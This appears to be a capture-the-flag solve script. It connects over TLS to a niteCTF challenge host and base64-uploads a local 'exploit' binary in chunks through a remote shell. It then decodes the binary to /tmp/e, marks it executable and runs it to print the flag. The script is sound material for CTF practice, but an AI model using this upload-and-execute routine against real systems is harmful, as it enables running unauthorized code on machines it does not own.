#!/usr/bin/env python3
import socket, ssl, base64, sys, time, select
HOST = "tinyknight-8aa2f2512c118f06.challsc.nitectf.com"
PORT = 1337
BIN  = "exploit"
DEST = "/tmp/e"

ctx = ssl._create_unverified_context()
raw = socket.create_connection((HOST, PORT), timeout=20)
s = ctx.wrap_socket(raw, server_hostname=HOST)
s.setblocking(False)
buf = bytearray()

def drain(seconds):
    end = time.time() + seconds
    while time.time() < end:
        r, _, _ = select.select([s], [], [], 0.2)
        if not r:
            continue
        try:
            d = s.recv(65536)
        except (ssl.SSLWantReadError, BlockingIOError):
            continue
        if not d:
            return False
        sys.stdout.buffer.write(d); sys.stdout.buffer.flush()
        buf.extend(d)
    return True

def wait_prompt(timeout=60.0, marker=b"$ ", alt=b"# "):
    global buf
    end = time.time() + timeout
    while time.time() < end:
        r, _, _ = select.select([s], [], [], 0.5)
        if not r:
            continue
        try:
            d = s.recv(65536)
        except (ssl.SSLWantReadError, BlockingIOError):
            continue
        if not d:
            raise EOFError("connection closed")
        sys.stdout.buffer.write(d); sys.stdout.buffer.flush()
        buf.extend(d)
        i = buf.find(marker)
        j = buf.find(alt) if alt else -1
        if j != -1 and (i == -1 or j < i):
            i = j
            marker = alt
        if i != -1:
            del buf[:i + len(marker)]
            return True
    return False

def send_line(data):
    s.sendall(data)

def run():
    # wait for the shell prompt (send a nudge if boot is slow)
    if not wait_prompt(90):
        print("\n[!] no initial prompt, sending newline")
        send_line(b"\n")
        if not wait_prompt(30):
            print("\n[!] still no prompt"); return

    data = base64.b64encode(open(BIN, "rb").read())
    print(f"\n[*] binary {len(open(BIN,'rb').read())} bytes, b64 {len(data)} chars")
    size = 3500
    nchunks = (len(data) + size - 1) // size
    for i in range(nchunks):
        chunk = data[i*size:(i+1)*size]
        redir = b">" if i == 0 else b">>"
        cmd = b"echo " + chunk + b" " + redir + b" " + DEST.encode() + b".b64\n"
        print(f"\n[*] chunk {i+1}/{nchunks} (line {len(cmd)} bytes)")
        send_line(cmd)
        if not wait_prompt(30):
            print("\n[!] no prompt after chunk"); return

    print("\n[*] decoding")
    send_line(b"base64 -d " + DEST.encode() + b".b64 > " + DEST.encode() + b"\n")
    if not wait_prompt(30):
        print("\n[!] no prompt after base64"); return

    print("\n[*] chmod")
    send_line(b"chmod 755 " + DEST.encode() + b"\n")
    if not wait_prompt(30):
        print("\n[!] no prompt after chmod"); return

    print("\n[*] running exploit")
    send_line(DEST.encode() + b"\n")

    # read everything until the shell prints the next prompt (captures the flag)
    if wait_prompt(60):
        print("\n[*] exploit finished (back at shell prompt)")
    else:
        print("\n[!] no prompt after exploit (see output above)")

try:
    run()
except Exception as e:
    print(f"\n[!] {type(e).__name__}: {e}")
finally:
    try: s.close()
    except Exception: pass
